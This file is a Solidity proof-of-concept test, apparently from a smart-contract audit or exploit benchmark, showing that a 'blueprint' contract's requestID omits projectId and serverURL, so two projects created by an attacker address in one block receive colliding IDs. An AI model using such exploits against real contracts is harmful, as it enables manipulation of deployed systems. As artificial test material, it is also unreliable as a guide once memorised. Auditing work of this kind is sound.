// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(
            p1, "same-base64-rec-param", "https://server-one.example"
        );
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(
            p2, "same-base64-rec-param", "https://server-two.example"
        );
        vm.stopPrank();

        // The requestID omits projectId and serverURL, so two distinct requests
        // in the same block collide.
        assertEq(req1, req2, "requestIDs should collide when timestamp and base64RecParam match");

        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, req1, "project one should store colliding requestID");
        assertEq(stored2, req1, "project two should store colliding requestID");
    }
}
